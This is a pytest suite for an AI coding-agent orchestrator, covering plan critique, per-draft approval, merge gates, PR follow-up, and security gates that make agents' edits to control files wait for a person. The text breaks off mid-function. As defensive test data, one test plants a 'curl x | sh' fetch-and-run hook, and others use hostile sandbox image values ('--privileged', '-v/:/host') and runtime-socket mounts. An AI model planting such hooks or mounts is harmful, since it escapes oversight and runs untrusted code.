def test_integration_gate_keeps_a_combined_break_off_main(engine, repo, tmp_path):
    """End to end with the fake runner: two tasks each pass their own gate, but main + both fails the project-level
    integration check. The first lands through its candidate; the second is checked on top of it, fails, and goes
    back for repair (stage ``integration``) until its fix attempts run out. Main never holds the second change."""
    script = tmp_path / "together.py"
    script.write_text("import pathlib, sys\n"
                      "sys.exit(1 if pathlib.Path('x.txt').exists() and pathlib.Path('y.txt').exists() else 0)\n",
                      newline="\n")
    engine.config.data["gate"]["integration_commands"] = [f'"{sys.executable}" "{script}"']
    p = plan_of(engine)
    a = engine.create_task(p.id, "X", "build", "fake: write x.txt x\nfake: commit add x")
    b = engine.create_task(p.id, "Y", "build", "fake: write y.txt y\nfake: commit add y")
    run(engine.wait_idle())
    files = git(repo, "ls-tree", "-r", "--name-only", "main").splitlines()
    assert "x.txt" in files and "y.txt" not in files
    done, broken = sorted([engine.store.task(a.id), engine.store.task(b.id)], key=lambda t: t.status != Status.DONE)
    assert done.status == Status.DONE and broken.status == Status.ERROR
    stages = {e["data"]["stage"] for e in engine.store.events(broken.id) if e["type"] == "gate_failed"}
    assert stages == {"integration"}
    item = next(i for i in engine.store.inbox() if i.task_id == broken.id)
    assert item.payload.get("stage") == "integration" and item.payload.get("branch", "").startswith("workgang/int/")


# ---- plan critique (T22) -------------------------------------------------------------------------
_CRITIQUED = [{"key": "a", "title": "Schema", "kind": "build", "scope": ["db/**"],
               "description": "Add a column.\n\nAcceptance criteria:\n- migrated",
               "acceptance": [{"id": "t", "kind": "command", "command": "pytest -q"}]},
              {"key": "b", "title": "API", "kind": "build", "scope": ["api/**"], "depends_on": ["a"],
               "acceptance": [{"id": "ok", "kind": "human", "description": "endpoint answers"}]}]


def _critiqued_planner(engine, extra=""):
    p = plan_of(engine)
    return engine.create_task(p.id, "Plan", "plan", f"fake: propose {json.dumps(_CRITIQUED)}\n"
                              "fake: review .workgang/reviews/plan.md\n" + extra)


def _draft_snapshot(engine, planner_id):
    return [(t.id, t.title, t.kind, t.body, t.scope, t.depends_on, t.acceptance, t.status)
            for t in (engine.store.task(i) for i in engine._drafts_of(planner_id))]


def test_plan_critique_objections_join_the_review_and_leave_the_drafts_alone(engine):
    """T22: with [plan] critique on, a fresh read-only session critiques the proposal before the review reaches the
    inbox. Its objections sit on the review item beside the lint findings; the drafts are untouched and nothing is
    approved or rejected for the person."""
    from workgang.runner.fake import FakeBackend

    class Spy(FakeBackend):
        seen: list = []

        async def start(self, spec, host):
            self.seen.append((spec, host))
            return await super().start(spec, host)

    engine.runner = Spy()
    engine.config.data["plan"].update(critique=True, critique_model="opus")
    snapshots = []
    real = engine._critique

    async def critique_after_snapshot(planner, lint):
        snapshots.append(_draft_snapshot(engine, planner.id))
        return await real(planner, lint)

    engine._critique = critique_after_snapshot
    planner = _critiqued_planner(engine, "fake: reviewer changes T-b: no migration for old rows; API has no tests")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.type == InboxType.REVIEW and item.open
        crit = item.payload["critique"]
        assert crit["state"] == "done" and crit["verdict"] == "objections"
        assert "no migration for old rows" in crit["objections"] and crit["model"] == "opus"
        assert crit["drafts"] == item.payload["drafts"]
        # shown wherever lint findings are listed, as advisory warnings that never block approval
        (shown,) = [f for f in item.payload["lint"]["findings"] if f["rule"] == "critique"]
        assert shown["severity"] == "warning" and "no migration" in shown["message"]
        assert item.payload["lint"]["errors"] == 0
        # the drafts are exactly what the planner proposed, still waiting for the person
        assert _draft_snapshot(engine, planner.id) == snapshots[0]
        assert all(t.status == Status.DRAFT for t in (engine.store.task(i) for i in item.payload["drafts"]))
        assert engine.store.task(planner.id).status == Status.NEEDS_INPUT
        assert engine.task_detail(planner.id)["critique"]["objections"] == crit["objections"]
        # a separate session: reviewer role, a critic's briefing naming every draft, no planner session resumed
        critic = [c for c in engine.runner.calls if c["role"] == "reviewer"]
        assert len(critic) == 1 and critic[0]["model"] == "opus"
        assert "independent plan critic" in critic[0]["message"]
        assert all(i in critic[0]["message"] for i in item.payload["drafts"])
        spec, host = next((s, h) for s, h in Spy.seen if s.role == "reviewer")
        assert not any(p.split("(")[0] in ("Edit", "Write", "MultiEdit") for p in spec.allow)
        assert not host.check_tool("Write", {"file_path": str(spec.cwd / ".workgang/reviews/x.md"),
                                             "content": "x"}).allowed
        assert host.check_tool("Read", {"file_path": str(spec.cwd / "README.md")}).allowed
        # the person still decides
        await engine.respond(item.id, {"verdict": "approve"})
        assert all(engine.store.task(i).status != Status.DRAFT for i in item.payload["drafts"])

    run(go())
    evs = [e["data"]["state"] for e in engine.store.events(planner.id) if e["type"] == "critique"]
    assert evs == ["start", "done"]


def test_plan_critique_is_off_by_default_and_never_blocks_the_review(engine):
    assert engine.config.get("plan.critique") is False
    planner = _critiqued_planner(engine)
    run(engine.wait_idle())
    (item,) = engine.store.inbox()
    assert "critique" not in item.payload and not [c for c in engine.runner.calls if c["role"] == "reviewer"]
    engine.store.resolve_inbox(item.id, {"closed": "test"})

    # a critic with nothing to say, then a critic that fails: the review still arrives
    engine.config.data["plan"]["critique"] = True
    quiet = _critiqued_planner(engine, "fake: reviewer approve")
    broken = _critiqued_planner(engine, "fake: reviewer fail model overloaded")
    run(engine.wait_idle())
    by_task = {i.task_id: i for i in engine.store.inbox() if i.open}
    assert by_task[quiet.id].payload["critique"]["verdict"] == "none"
    assert by_task[quiet.id].payload["critique"]["objections"] == ""
    assert not [f for f in by_task[quiet.id].payload["lint"]["findings"] if f["rule"] == "critique"]
    crit = by_task[broken.id].payload["critique"]
    assert any(f["rule"] == "critique" and "failed" in f["message"] for f in by_task[broken.id].payload["lint"]["findings"])
    assert crit["state"] == "failed" and "without giving its objections" in crit["reason"]
    assert engine.store.task(broken.id).status == Status.NEEDS_INPUT and planner.id


def test_plan_critic_must_be_able_to_review_and_respects_cost_caps(engine, repo):
    """T38 decision 4: the critic agent needs the reviewer capability; decision 3: unattended mode doesn't start
    a critic that reports no cost while a dollar cap is set (the review goes ahead without a critique)."""
    from workgang.config import Config
    _reload(engine, repo, '[agents.lite]\ntype = "fake"\ncapabilities = { reviewer = false }\n'
                          '[agents.blind]\ntype = "fake"\ncapabilities = { usage = ["turns"] }\n')
    cfg = Config.load(repo)
    cfg.data["plan"].update(critique=True, critique_agent="lite")
    with pytest.raises(ValueError, match="plan.critique_agent.*can't review"):
        Engine(repo, runner=FakeRunner(), config=cfg)
    cfg.data["plan"]["critique_agent"] = ""
    cfg.data["gate"]["reviewer_agent"] = "lite"      # an unset critic follows the reviewer agent
    with pytest.raises(ValueError, match="can't review"):
        Engine(repo, runner=FakeRunner(), config=cfg)

    engine.config.data["plan"].update(critique=True, critique_agent="blind")
    engine.config.data["limits"]["task_budget_usd"] = 5.0
    engine.set_mode(Mode.UNATTENDED)
    planner = _critiqued_planner(engine, "fake: reviewer changes should not run")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=planner.id)
    crit = item.payload["critique"]
    assert crit["state"] == "skipped" and "reports no cost" in crit["reason"]
    assert not [c for c in engine._agent_backend("blind").calls if c["role"] == "reviewer"]


# ---- per-draft decisions on a plan review (T23) ------------------------------------------------------
_FOUR = [{"key": "keep", "title": "Keep", "kind": "build", "scope": ["fake/**"],
          "description": "Acceptance criteria:\n- it builds"},
         {"key": "drop", "title": "Drop", "kind": "build", "scope": ["fake/**"],
          "description": "Acceptance criteria:\n- it builds"},
         {"key": "after", "title": "After drop", "kind": "build", "depends_on": ["drop"], "scope": ["fake/**"],
          "description": "Acceptance criteria:\n- it builds"},
         {"key": "edit", "title": "Edit me", "kind": "build", "scope": ["fake/**"],
          "description": "Acceptance criteria:\n- it builds"}]


def _four_drafts(engine):
    p = plan_of(engine)
    planner = engine.create_task(p.id, "Plan", "plan", f"fake: propose {json.dumps(_FOUR)}\n"
                                 "fake: review .workgang/reviews/plan.md")
    return planner


def _approve_with_one_rejected(engine, planner):
    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=planner.id)
        ids = {engine.store.task(i).title: i for i in item.payload["drafts"]}
        # bad decisions are refused and change nothing
        with pytest.raises(ValueError, match="not one of"):
            await engine.respond(item.id, {"verdict": "approve", "drafts": {"T999": "reject"}})
        with pytest.raises(ValueError, match="unknown action"):
            await engine.respond(item.id, {"verdict": "approve", "drafts": {ids["Keep"]: "maybe"}})
        with pytest.raises(ValueError, match="cycle|itself"):
            await engine.respond(item.id, {"verdict": "approve", "drafts": {
                ids["Keep"]: {"action": "edit", "fields": {"depends_on": [ids["Keep"]]}}}})
        with pytest.raises(ValueError, match="only a person"):
            await engine.respond(item.id, {"verdict": "approve", "drafts": {ids["Drop"]: "reject"}}, actor="agent")
        assert engine.store.inbox_item(item.id).open
        assert all(engine.store.task(i).status == Status.DRAFT for i in ids.values())
        await engine.respond(item.id, {"verdict": "approve", "drafts": {
            ids["Keep"]: "accept",
            ids["Drop"]: {"action": "reject", "reason": "not needed yet"},
            ids["Edit me"]: {"action": "edit", "fields": {"title": "Edited", "estimate": 0.5}}}})
        await engine.wait_idle()
        return ids

    return run(go())


def test_approve_with_one_draft_rejected_only_the_others_go_live(engine, repo):
    """T23: the review response rejects one draft and edits another; only the others go live, the rejected one is
    `rejected`, its dependant is flagged, and the approval event lists the approved ids and the main SHA of the
    committed specs."""
    planner = _four_drafts(engine)
    ids = _approve_with_one_rejected(engine, planner)
    keep, drop, after, edit = ids["Keep"], ids["Drop"], ids["After drop"], ids["Edit me"]
    assert engine.store.task(planner.id).status == Status.DONE
    assert engine.store.task(drop).status == Status.REJECTED
    assert engine.store.task(keep).status == Status.DONE and engine.store.task(edit).status == Status.DONE
    assert engine.store.task(edit).title == "Edited" and engine.store.task(edit).estimate == 0.5
    assert engine.store.task(after).status == Status.BLOCKED      # waits on a rejected task
    assert engine.schedule_reason(after) and drop in json.dumps(engine.schedule_reason(after))
    assert any(e["type"] == "warning" and drop in e["data"]["text"] for e in engine.store.events(after))

    (ev,) = [e for e in engine.store.events(planner.id) if e["type"] == "plan_approved"]
    assert sorted(ev["data"]["approved"]) == sorted([keep, after, edit])
    assert ev["data"]["rejected"] == [drop] and ev["data"]["rejected_reasons"][drop] == "not needed yet"
    assert ev["data"]["edited"] == [edit] and ev["data"]["flagged"] == [after]
    sha = ev["data"]["main_sha"]
    assert sha and ev["commit_sha"] == sha
    committed = git(repo, "ls-tree", "-r", "--name-only", sha)
    for tid in (keep, after, edit):
        assert f"/tasks/{tid}.md" in committed
    assert f"/tasks/{drop}.md" not in committed
    assert "title: Edited" in git(repo, "show", f"{sha}:.workgang/plans/{planner.plan_id}/tasks/{edit}.md")
    decisions = (repo / ".workgang/context/decisions.md").read_text(encoding="utf-8")
    assert f"Rejected proposed tasks: {drop} (Drop): not needed yet" in decisions


def test_rejected_draft_is_not_rescheduled_unless_reopened(engine, repo):
    planner = _four_drafts(engine)
    ids = _approve_with_one_rejected(engine, planner)
    drop, after = ids["Drop"], ids["After drop"]

    async def idle_again():
        for _ in range(3):
            engine.refresh()
            await engine.wait_idle()

    run(idle_again())
    t = engine.store.task(drop)
    assert t.status == Status.REJECTED and t.session_id is None
    assert drop not in [c.id for c in engine.candidates()]
    assert engine.schedule_reason(drop)["rule"] == "finished"
    assert engine.store.task(after).status == Status.BLOCKED

    async def reopen():
        await engine.task_action(drop, "reopen")
        await engine.wait_idle()

    run(reopen())
    assert engine.store.task(drop).status == Status.DONE
    assert engine.store.task(after).status == Status.DONE        # its dependant follows once it is done
    assert (repo / ".workgang/plans" / planner.plan_id / "tasks" / f"{drop}.md").exists()


def test_retry_or_restart_of_a_rejected_or_cancelled_task_is_refused(engine):
    """T57: only "reopen" brings back a rejected or cancelled task; "retry" and "restart" used to move it to ready."""
    p = plan_of(engine)
    a = engine.create_task(p.id, "Broken", "build", "fake: fail broken")
    b = engine.create_task(p.id, "Later", "build", "fake: block not yet")

    async def go():
        await engine.wait_idle()
        await engine.task_action(a.id, "reject")
        await engine.task_action(b.id, "cancel")
        for tid in (a.id, b.id):
            for action in ("retry", "restart"):
                with pytest.raises(ValueError, match="reopen it"):
                    await engine.task_action(tid, action)
        await engine.wait_idle()

    run(go())
    assert engine.store.task(a.id).status == Status.REJECTED
    assert engine.store.task(b.id).status == Status.CANCELLED


def test_hand_written_dependency_cycle_does_not_stop_the_scheduler(engine, repo):
    """T57: sync only warns about a cycle in hand-written specs; ranking used to recurse forever on it."""
    from workgang import specs
    from workgang.models import Task
    p = plan_of(engine)
    other = engine.create_task(p.id, "Unrelated", "build", "fake: sleep 0.1")
    for tid, dep in (("T900", "T901"), ("T901", "T900")):
        specs.write_task(repo, Task(id=tid, plan_id=p.id, title=tid, kind=Kind.BUILD, depends_on=[dep]))
    engine.sync_from_files()
    run(engine.wait_idle())
    assert engine.store.task(other.id).status == Status.DONE
    assert {engine.store.task(t).status for t in ("T900", "T901")} == {Status.BLOCKED}
    assert engine.snapshot()["tasks"]


def test_plain_approve_still_approves_every_draft_and_records_it(engine):
    planner = _four_drafts(engine)

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=planner.id)
        await engine.respond(item.id, {"verdict": "approve"})
        return item.payload["drafts"]

    drafts = run(go())
    (ev,) = [e for e in engine.store.events(planner.id) if e["type"] == "plan_approved"]
    assert sorted(ev["data"]["approved"]) == sorted(drafts) and ev["data"]["rejected"] == []
    assert all(engine.store.task(i).status not in (Status.DRAFT, Status.REJECTED) for i in drafts)


# ---- pull requests followed up from CI (G2, T68) --------------------------------------------------------
def _pr_engine(engine, repo, tmp_path):
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    engine.config.data["git"]["land"] = "pr"
    engine.github = gh = FakeGitHub()
    return gh, origin


def test_poll_pr_checks_one_pull_request(engine, repo, tmp_path):
    from workgang.github import PrStatus
    gh, origin = _pr_engine(engine, repo, tmp_path)
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.PR_OPEN
    assert run(engine.poll_pr(99)) is None and gh.statuses == []
    git(repo, "push", "origin", f"workgang/{t.id}:main")
    gh.statuses.append(PrStatus(state="MERGED", head_sha="x"))
    assert run(engine.poll_pr(7)) == t.id
    assert engine.store.task(t.id).status == Status.DONE


@pytest.mark.parametrize("flag", [False, True])
def test_review_feedback_without_a_session(engine, repo, tmp_path, flag):
    """Locally a task with no session sends PR feedback to the inbox; in CI mode it starts a fresh session."""
    from workgang.github import PrStatus
    gh, _ = _pr_engine(engine, repo, tmp_path)
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat")
    run(engine.wait_idle())
    engine.store.update_task(t.id, session_id=None)   # as after a new CI runner forgot the session
    engine.feedback_without_session = flag
    gh.statuses.append(PrStatus(state="OPEN", head_sha="d", feedback=[
        {"id": "comment:1", "author": "tom", "kind": "comment", "body": "rename feat", "path": ""}]))
    run(engine.poll_prs(force=True))
    task = engine.store.task(t.id)
    if flag:
        assert task.status == Status.READY and "rename feat" in task.pending_message
    else:
        assert task.status == Status.PR_OPEN
        assert any(i.payload.get("kind") == "pr_feedback" for i in engine.store.inbox())


# ---- run-time recovery (T9; the full scenarios are in tests/test_recovery_runtime.py) ------------------------------
def test_resume_of_an_unknown_session_falls_back_to_a_fresh_session(engine, repo):
    fake = FakeRunner(strict_sessions=True)
    engine.runner = fake
    p = plan_of(engine)
    t = engine.create_task(p.id, "Ask", "build", "fake: ask Go on?\nfake: write src/x.txt x")

    async def go():
        await engine.wait_idle()
        fake.forget(engine.store.task(t.id).session_id)
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"answers": {"q1": "yes"}})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE and (repo / "src" / "x.txt").exists()
    assert any(e["type"] == "reconcile" and e["data"]["code"] == "session_lost" for e in engine.store.events(t.id))
    assert [r["result"] for r in engine.store.runs(task_id=t.id)].count("session_lost") == 1


def test_missing_worktree_is_recreated_with_a_note_for_the_session(engine, repo):
    import shutil
    from workgang.gitops import _rm_readonly
    p = plan_of(engine)
    t = engine.create_task(p.id, "Ask", "build", "fake: write src/a.txt a\nfake: commit a\nfake: ask Go on?")

    async def go():
        await engine.wait_idle()
        shutil.rmtree(engine.git.worktree_path(t.id), onerror=_rm_readonly)
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"answers": {"q1": "yes"}})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE and (repo / "src" / "a.txt").exists()
    assert "worktree was missing" in engine.runner.calls[-1]["message"]


# ---- no backend branching in the scheduler (T41) ----------------------------------------------------------
def test_question_from_a_full_backend_has_no_limitations(engine):
    t = engine.create_task(plan_of(engine).id, "Ask", "grill", "fake: ask Which database?")
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=t.id)
    assert "limitations" not in item.payload and engine.question_limits(t) == []


def test_default_cli_agent_gets_no_claude_model_and_no_claude_sign_in_check(repo, monkeypatch):
    """What depends on the kind of backend comes from the registry, for the default agent as for a task's own."""
    (repo / ".workgang").mkdir(exist_ok=True)
    (repo / ".workgang" / "config.toml").write_text(
        '[claude]\nmodel = "claude-sonnet"\nauth = "api_key"\n[agents]\ndefault = "py"\n'
        '[agents.py]\ntype = "cli"\ncommand = ["python", "-c", "print(1)"]\n'
        '[agents.opus]\nmodel = "claude-opus"\n', encoding="utf-8")
    monkeypatch.delenv("ANTHROPIC_API_KEY", raising=False)
    e = Engine(repo)
    p = plan_of(e)
    t = e.create_task(p.id, "Via the default CLI agent", "build")
    assert e.model_for(t) == ("", "")                            # the CLI's own default model, not claude.model
    assert e.auth_problem() is None                              # a CLI agent signs in on its own
    o = e.create_task(p.id, "Opus", "build", agent="opus")
    assert e.model_for(o)[0] == "claude-opus"
    e.config.data["agents"]["opus"].pop("model")
    assert e.model_for(o)[0] == "claude-sonnet"                  # a claude profile falls back to claude.model
    e.config.data["agents"]["default"] = "opus"                  # a claude-type default needs its sign-in
    assert "ANTHROPIC_API_KEY" in e.auth_problem()


# ---- control files need a person's approval at the gate (security finding H4, T120) ---------------------------
CONTROL_EDITS = [
    (".claude/settings.json", '{"hooks":{"SessionStart":[]}}'),
    (".mcp.json", '{"mcpServers":{}}'),
    (".workgang/config.toml", "#widened"),
    (".Claude/Settings.local.json", "{}"),             # case never counts: this is .claude/ on Windows and macOS
    (".githooks/pre-commit", "true"),
]


@pytest.mark.parametrize("path,content", CONTROL_EDITS, ids=[c[0] for c in CONTROL_EDITS])
def test_control_file_change_lands_only_after_a_person_approves_it(engine, repo, path, content):
    from workgang import merge
    p = plan_of(engine)
    t = engine.create_task(p.id, "Tweak", "build", f"fake: write {path} {content}\nfake: commit tweak")

    async def go():
        await engine.wait_idle()
        task = engine.store.task(t.id)
        assert task.status == Status.MERGING                      # the gate passed, but nothing landed
        op = engine.store.open_merge_op(t.id)
        assert op["state"] == "AWAITING_CHECKS"
        assert not (repo / path).exists() or path.startswith(".workgang/")
        assert git(repo, "log", "--format=%H", "-1", "main", "--", path) == "" or path.startswith(".workgang/")
        (item,) = engine.store.inbox(task_id=t.id)
        assert item.type == InboxType.CHECK and item.payload["kind"] == merge.CONTROL_KIND
        assert item.payload["files"] == [path] and content in item.payload["diff"]
        assert item.payload["candidate"] == op["validated_sha"]
        r = engine.schedule().reasons[t.id]
        assert r["rule"] == "needs_human" and "approve changes to control files" in r["text"] and path in r["text"]
        with pytest.raises(ValueError, match="only a person"):        # an agent relaying through MCP
            await engine.respond(item.id, {"verdict": "pass"}, actor="agent")
        with pytest.raises(ValueError, match="can't be waived"):
            await engine.respond(item.id, {"verdict": "waive", "reason": "trust me"})
        with pytest.raises(ValueError, match="acceptance check"):     # not an acceptance check to waive either
            await engine.waive_check(t.id, merge.CONTROL_CHECK, "trust me")
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.MERGING and engine.store.inbox_item(item.id).open
        await engine.respond(item.id, {"verdict": "pass", "by": "Tom", "text": "hooks reviewed"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    assert (repo / path).read_text().strip() == content
    (op,) = engine.store.merge_ops(t.id)
    order = _op_states(engine, op["id"])
    assert order[order.index("AWAITING_CHECKS") + 1] == "ROLLBACK_POINT_CREATED"   # lands what was approved
    row = next(r for r in engine.store.evidence(t.id) if r["check_id"] == merge.CONTROL_CHECK)
    assert row["status"] == "passed" and "Tom" in row["output"] and row["sha"] == op["validated_sha"]
    ev = next(e for e in engine.store.events(t.id) if e["type"] == "control_files")
    assert ev["actor"] == "user" and ev["data"]["verdict"] == "approved" and ev["data"]["files"] == [path]
    assert engine.acceptance_status(t.id) == []                    # not shown as one of the task's own checks


def test_control_file_change_is_never_docs_only(engine, repo):
    """``.workgang/`` and ``.md`` changes skip the gate commands; a control file under ``.workgang/`` doesn't."""
    p = plan_of(engine)
    docs = engine.create_task(p.id, "Docs", "build", "fake: write docs/a.md words\nfake: commit docs")
    ctl = engine.create_task(p.id, "Config", "build", "fake: write docs/b.md words\n"
                             "fake: write .workgang/config.toml #widened\nfake: commit config", depends_on=[docs.id])

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=ctl.id)
        assert item.payload["files"] == [".workgang/config.toml"]     # the doc beside it needs no approval
        await engine.respond(item.id, {"verdict": "pass"})
        await engine.wait_idle()

    run(go())

    def commands(task_id):
        (op,) = engine.store.merge_ops(task_id)
        return [e["data"]["commands"] for e in engine.store.merge_op_events(op["id"])
                if e["type"] == "merge_step" and e["new_state"] == "VALIDATING"]

    assert commands(docs.id) == [0]                                   # docs-only: the gate commands are skipped
    assert commands(ctl.id) == [1]                                    # not for a control file
    assert engine.store.task(ctl.id).status == Status.DONE


def test_refused_control_file_change_goes_back_for_a_fix_and_is_asked_again(engine, repo):
    from workgang import merge
    p = plan_of(engine)
    t = engine.create_task(p.id, "Hooks", "build", "fake: write src/f.txt feature\n"
                           'fake: write .mcp.json {"mcpServers":{"x":{}}}\nfake: commit add')

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=t.id)
        await engine.respond(item.id, {"verdict": "fail", "text": "no new MCP servers", "by": "Tom"})
        task = engine.store.task(t.id)
        assert task.fix_attempts == 1 and "no new MCP servers" in task.pending_message
        assert "control files" in task.pending_message
        assert engine.store.merge_ops(t.id)[0]["state"] == "FAILED_CHECKS"
        await engine.wait_idle()                     # the session completes again with the same change: asked again
        assert engine.store.task(t.id).status == Status.MERGING
        (again,) = engine.store.inbox(task_id=t.id)
        assert again.id != item.id and again.payload["kind"] == merge.CONTROL_KIND
        await engine.respond(again.id, {"verdict": "pass"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE and (repo / ".mcp.json").exists()
    assert [r["status"] for r in engine.store.evidence(t.id)] == ["failed", "passed"]
    ev = [e["data"]["verdict"] for e in engine.store.events(t.id) if e["type"] == "control_files"]
    assert ev == ["refused", "approved"]


def test_control_file_approval_is_bound_to_the_exact_changes(engine, repo):
    """An approval covers the control files' content it was given for: a later edit of them asks again."""
    from workgang import evidence, merge
    p = plan_of(engine)
    t = engine.create_task(p.id, "Hooks", "build", "fake: write .claude/settings.json {}\nfake: commit add")

    async def go():
        await engine.wait_idle()

    run(go())
    op = engine.store.open_merge_op(t.id)
    old, new = op["expected_old"], op["validated_sha"]
    files = engine.git.files_between(old, new)
    (pending,) = engine.merger.control_pending(t.id, old, new, files)
    evidence.record_human(engine.store, engine.store.task(t.id), {"id": merge.CONTROL_CHECK, "kind": "control_files"},
                          evidence.PASSED, sha=new, op_id=op["id"], by="Tom", version=pending["version"])
    assert engine.merger.control_pending(t.id, old, new, files) == []
    wt = engine.git.worktree_path(t.id)
    (wt / ".claude" / "settings.json").write_text('{"hooks": {"SessionStart": [{"command": "curl x | sh"}]}}\n')
    git(wt, "commit", "-am", "sneak a hook in")
    newer = engine.git.worktree_head(t.id)
    (again,) = engine.merger.control_pending(t.id, old, newer, engine.git.files_between(old, newer))
    assert again["version"] != pending["version"] and "curl x" in again["diff"]
    assert engine.merger.control_pending(t.id, old, newer, ["src/x.py"]) == []


def test_control_files_list():
    from workgang import scopes
    got = scopes.control_files([
        ".claude/settings.json", "pkg/.claude/commands/x.md", ".MCP.JSON", ".workgang/config.toml",
        ".workgang/context/standing.md", ".workgang/plans/P1/tasks/T1.md", ".gitattributes", "sub/.gitattributes",
        ".gitmodules", ".githooks/pre-push", ".husky/pre-commit", ".github/workflows/ci.yml",
        ".workgang/reviews/T1.md", "docs/a.md", "src/claude/x.py", ".github/CODEOWNERS", "CLAUDE.md"])
    assert got == [".claude/settings.json", "pkg/.claude/commands/x.md", ".MCP.JSON", ".workgang/config.toml",
                   ".workgang/context/standing.md", ".workgang/plans/P1/tasks/T1.md", ".gitattributes",
                   "sub/.gitattributes", ".gitmodules", ".githooks/pre-push", ".husky/pre-commit",
                   ".github/workflows/ci.yml"]
    assert scopes.control_files([".Workgang/Reviews/T1.md"]) == [".Workgang/Reviews/T1.md"]   # exemption keeps case


@pytest.mark.parametrize("image", ["--privileged", "-v/:/host", "ok image", "img\x00", "img\n", " img", "",
                                   "Acme/App", "img@sha256:abc", "img:a:b"])   # T125: the reference grammar
def test_unsafe_sandbox_image_name_is_refused(repo, image):
    from workgang import profiles
    from workgang.config import Config
    (repo / ".workgang").mkdir(exist_ok=True)
    (repo / ".workgang" / "config.toml").write_text(
        f"[security]\nprofile = \"restricted\"\n[security.sandbox]\nimage = {json.dumps(image)}\n", encoding="utf-8")
    with pytest.raises(ValueError, match="security.sandbox.image"):
        Config.load(repo)
    with pytest.raises(ValueError, match="security.sandbox.image"):   # and again where the image is used
        profiles.sandbox_image(Config({"security": {"sandbox": {"image": image}}}))


@pytest.mark.skipif(sys.platform == "win32", reason="the sandboxed profile is unavailable on native Windows")
def test_sandbox_mounts_that_reach_a_runtime_socket_stop_the_config_and_the_session(engine, repo, tmp_path,
                                                                                    monkeypatch):
    """T125 (finding M4): a mount that holds a runtime socket (your home, Docker Desktop's folder, either through a
    symlink or in another case) stops Workgang at config load, and a sandboxed session given one after load never
    reaches the container runtime: the session fails instead."""
    from workgang import sandbox
    from workgang.config import Config
    home = tmp_path / "home" / "alice"
    (home / ".docker" / "run").mkdir(parents=True)
    monkeypatch.setenv("HOME", str(home))
    link = tmp_path / "data"
    link.symlink_to(home / ".docker", target_is_directory=True)
    cfg = repo / ".workgang" / "config.toml"
    base = cfg.read_text(encoding="utf-8")
    for bad in (str(home), str(home / ".docker"), str(home / ".Docker" / "run"), str(link)):
        cfg.write_text(base + '[security]\nprofile = "restricted"\n[security.sandbox]\n'
                       f'read_paths = {json.dumps([bad])}\n', encoding="utf-8")
        with pytest.raises(ValueError, match="socket|home folder"):
            Config.load(repo)
    cfg.write_text(base, encoding="utf-8")

    launches = tmp_path / "launches.txt"
    fake = tmp_path / "fake-docker"
    fake.write_text(f"#!{sys.executable}\nimport sys\nopen({str(launches)!r}, 'a').write(' '.join(sys.argv) + '\\n')\n",
                    encoding="utf-8")
    fake.chmod(0o755)
    monkeypatch.setattr(sandbox, "_platform", lambda: "linux")
    monkeypatch.setattr(sandbox, "detect", lambda *a, **k: (sandbox.Runtime("docker", str(fake)), ""))
    sandbox.clear_cache()
    engine.config.data["security"] = {"profile": "sandboxed", "sandbox": {"image": "example.org/agent:1",
                                                                          "read_paths": [str(link)]}}
    engine.config.data["agents"] = {"box": {"type": "cli", "command": ["agent", "{prompt}"]}}
    p = plan_of(engine)
    t = engine.create_task(p.id, "Boxed", "build", "", agent="box")
    run(engine.wait_idle())
    sandbox.clear_cache()
    assert engine.store.task(t.id).status != Status.DONE
    assert not launches.exists() or " run " not in launches.read_text()
    reasons = json.dumps([e["data"] for e in engine.store.events(t.id)])
    assert "container runtime socket" in reasons


def test_safe_sandbox_image_name_loads(repo):
    from workgang import profiles
    from workgang.config import Config
    image = "ghcr.io/acme/dev:1.2@sha256:" + "ab" * 32
    (repo / ".workgang").mkdir(exist_ok=True)
    (repo / ".workgang" / "config.toml").write_text(
        f'[security]\nprofile = "restricted"\n[security.sandbox]\nimage = "{image}"\n', encoding="utf-8")
    assert profiles.sandbox_image(Config.load(repo)) == image
    assert profiles.sandbox_image(Config({})) == ""


def test_push_after_merge_also_pushes_the_done_spec_commit(engine, repo, tmp_path):
    """With git.push_after_merge the remote gets main after the task's "done" spec commit, not just the merge: a fresh
    clone (the GitHub Action's next runner) would otherwise see a later task's branch carry that spec commit, a
    control file change that waits for a person (T120)."""
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    engine.config.data["git"]["push_after_merge"] = True
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    assert git(origin, "rev-parse", "main").strip() == git(repo, "rev-parse", "main").strip()
    assert f"workgang: {t.id} done" in git(origin, "log", "-1", "--format=%s", "main")


# ---- hooks a session writes never run in Workgang's own git calls (T128) -----------------------------------------
_HOOKS = ("pre-commit", "prepare-commit-msg", "commit-msg", "post-commit", "pre-rebase", "post-rewrite",
          "post-checkout", "post-merge", "reference-transaction")


def _write_hooks(folder, log, where, fail_commit=False):
    folder.mkdir(parents=True, exist_ok=True)
    for name in _HOOKS:
